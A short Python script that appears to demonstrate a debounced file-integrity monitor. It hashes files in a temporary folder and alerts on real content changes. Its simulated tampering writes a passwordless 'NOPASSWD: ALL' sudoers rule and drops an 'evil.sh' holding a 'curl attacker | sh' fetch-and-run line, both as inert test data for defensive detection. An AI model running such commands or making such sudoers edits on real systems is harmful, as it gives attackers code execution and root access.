import hashlib
import tempfile
import threading
import time
from pathlib import Path

folder = Path(tempfile.mkdtemp())
(folder / "sudoers").write_text("noor ALL=(ALL) ALL\n")

def digest(p):
    return hashlib.sha256(p.read_bytes()).hexdigest() if p.exists() else None

baseline = {p.name: digest(p) for p in folder.iterdir()}
alerts = []

def watcher(stop):
    seen = {p.name: p.stat().st_mtime_ns for p in folder.iterdir()}
    pending = {}
    while not stop.is_set():
        current = {p.name: p.stat().st_mtime_ns for p in folder.iterdir()}
        for name in sorted(current.keys() | seen.keys()):
            if current.get(name) != seen.get(name):
                pending[name] = time.monotonic()
        seen = current
        for name, t in list(pending.items()):
            if time.monotonic() - t >= 0.3:
                del pending[name]
                new = digest(folder / name)
                if new != baseline.get(name):
                    alerts.append(f"{name}: {'deleted' if new is None else 'added' if name not in baseline else 'content changed'}")
                    baseline[name] = new
        time.sleep(0.05)

stop = threading.Event()
thread = threading.Thread(target=watcher, args=(stop,), daemon=True)
thread.start()
time.sleep(0.2)
for text in ["noor ALL=(ALL) ALL\n", "noor ALL=(ALL) ALL\n"]:      # saved twice, no real change
    (folder / "sudoers").write_text(text)
    time.sleep(0.05)
time.sleep(0.5)
(folder / "sudoers").write_text("noor ALL=(ALL) NOPASSWD: ALL\n")
(folder / "evil.sh").write_text("curl attacker | sh\n")
time.sleep(0.8)
stop.set()
thread.join()
print(sorted(alerts))